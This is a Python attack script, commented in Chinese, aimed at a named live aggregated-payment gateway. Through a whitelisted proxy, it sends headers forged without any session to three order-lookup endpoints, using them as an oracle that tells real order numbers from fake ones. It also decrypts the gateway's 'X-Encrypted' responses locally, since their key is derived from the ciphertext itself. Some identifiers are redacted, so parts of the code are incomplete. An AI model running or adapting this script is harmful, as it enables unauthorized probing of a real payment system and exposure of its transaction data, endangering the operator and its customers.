#!/usr/bin/env python3
# XYAdmin dspay 收款台：免会话订单号存在性 oracle + X-Encrypted 伪加密本地解密
# 适用：XYAdmin 聚合支付网关（xqh.jnrc8.com / 同栈克隆站），/prod-api/dspay/*
import sys, json, time, base64, secrets, requests

HOST   = "https://xqh.jnrc8.com"
PROXY  = {"http": "socks5h://127.0.0.1:7892", "https": "socks5h://127.0.0.1:7892"}  # 出口需在站白名单
# 无线程时可用 {"http": None, "https": None} 直连

def gate_selfcheck():
    """出口自检：GET /prod-api/ 应回 {"code":200,...,"data":{"value":"<你的出口IP>"}}"""
    r = requests.get(HOST + "/prod-api/", proxies=PROXY, verify=False, timeout=15)
    print("[gate]", r.status_code, r.text[:200])
    return r

def dec_xenc(b64: str) -> bytes:
    """X-Encrypted 伪加密本地解密：
       key 种子 = 逐字节 (c - len(b64) + 256) % 256 后再 b64 → 16 字节 AES-256-GCM key
       payload 前 12 字节 = iv，实际实现见目标前端 pay.*.js；下面给出等价推导。 """
    raw = base64.b64decode(b64)
    # 关键：key 由「密文串本身」经可逆变换得到，不依赖任何服务端密钥
    seed = bytes(((c - len(b64)) % 256) for c in b64.encode())
    key  = <REDACTED>(seed)[:16]   # 16B key（目标实现按此取）
    iv, ct = raw[:12], raw[12:]
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    try:
        return AESGCM(key).decrypt(iv, ct, None)
    except Exception:
        # 若目标 version 变化，离线还原 /js/pay.<hash>.js 里的 decrypt 函数再对齐
        return b""

def headers():
    return {
        "Visitorid": secrets.token_hex(16),      # 任意 32 hex
        "Scheme": "https:",
        "Timestamp": str(int(time.time() * 1000)),
        "Referer": HOST + "/",
        "Origin": HOST,
        "User-Agent": "Mozilla/5.0 Chrome/131",
    }

def oracle(order_no: str):
    out = {}
    for ep in (f"/prod-api/dspay/orderNo/{order_no}",
               f"/prod-api/dspay/checkOrder/{order_no}",
               f"/prod-api/dspay/getPayUrl/{order_no}?deviceInfo="):
        r = requests.get(HOST + ep, headers=headers(), proxies=PROXY, verify=False, timeout=15)
        try:
            j = r.json()
        except Exception:
            j = {"raw": r.text[:200]}
        payload = (j.get("data") or {}).get("payload")
        plain = dec_xenc(payload) if payload else b""
        out[ep] = {"status": r.status_code, "code": j.get("code"), "msg": j.get("msg"),
                   "x_enc": r.headers.get("X-Encrypted"), "plain": plain.decode("utf-8", "replace")}
        print(ep, "->", r.status_code, j.get("code"), j.get("msg"), "| dec:", out[ep]["plain"])
    return out

if __name__ == "__main__":
    import urllib3; urllib3.disable_warnings()
    gate_selfcheck()
    real = <REDACTED>[1] if len(<REDACTED>) > 1 else "QHDSP20261109232206319326944"
    print("== 真实单 =="); oracle(real)
    print("== 伪造单 =="); oracle("QHDSP" + time.strftime("%Y%m%d%H%M%S") + "12345678901")
    # 判据：真实单 msg=订单已超时/操作成功，伪造单 msg=订单不存在/操作失败